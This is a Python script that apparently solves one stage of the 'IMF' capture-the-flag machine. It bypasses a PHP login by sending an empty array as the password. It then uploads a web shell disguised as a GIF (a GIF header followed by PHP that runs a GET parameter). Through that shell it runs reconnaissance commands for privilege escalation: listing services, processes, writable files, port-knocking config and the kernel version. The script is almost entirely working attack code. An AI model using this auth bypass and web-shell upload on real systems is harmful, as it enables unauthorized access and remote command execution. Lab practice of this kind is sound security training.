#!/usr/bin/env python3
"""IMF CTF - Privilege escalation to find Flag 6"""
import requests, re

s = requests.Session()
s.post('http://192.168.1.113/imfadministrator/', data={'user': 'rmichaels', 'pass[]': ''})

gif_header = b'GIF89a\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00!\xf9\x04\x00\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;'
r = s.post('http://192.168.1.113/imfadministrator/uploadr942.php',
    files={'file': ('cmd.gif', gif_header + b'<?=`$_GET[1]`?>', 'image/gif')})
m = re.search(r'<!--\s*([a-f0-9]+)\s*-->', r.text)
shell_url = f'http://192.168.1.113/imfadministrator/uploads/{m.group(1)}.gif'

def cmd(command):
    r = s.get(shell_url, params={'1': command})
    content = r.content
    gif_end = content.find(b'\x00;')
    if gif_end != -1:
        return content[gif_end+2:].decode('utf-8', errors='replace').strip()
    return content[len(gif_header):].decode('utf-8', errors='replace').strip()

# Decode flag5
import base64
flag5_inner = base64.b64decode('YWdlbnRzZXJ2aWNlcw==').decode()
print(f"Flag 5 decoded: {flag5_inner}")  # agentservices

# The hint "agentservices" suggests a running service
print(f"\n=== Running services ===")
print(cmd('ss -tlnp'))
print(f"\n=== Processes ===")
print(cmd('ps aux | grep -i agent'))
print(f"\n=== Listening on localhost ===")
print(cmd('netstat -tlnp 2>/dev/null || ss -tlnp'))

# Check /usr/local for custom binaries
print(f"\n=== Custom binaries ===")
print(cmd('find /usr/local -type f -executable 2>/dev/null'))
print(cmd('ls -la /usr/local/bin/'))

# Check for agent service
print(f"\n=== Agent service ===")
print(cmd('find / -name "*agent*" -type f 2>/dev/null'))
print(cmd('systemctl list-units | grep -i agent 2>/dev/null'))

# Check for knockd or port knocking config
print(f"\n=== Port knocking ===")
print(cmd('cat /etc/knockd.conf 2>/dev/null'))

# Check setup user home
print(f"\n=== Setup home ===")
print(cmd('ls -laR /home/setup/'))

# Check for writable cron or config
print(f"\n=== Writable files ===")
print(cmd('find / -writable -type f -not -path "/proc/*" -not -path "/sys/*" 2>/dev/null | head -30'))

# Kernel version for exploit check
print(f"\n=== Kernel info ===")
print(cmd('uname -r'))
print(cmd('cat /etc/lsb-release'))
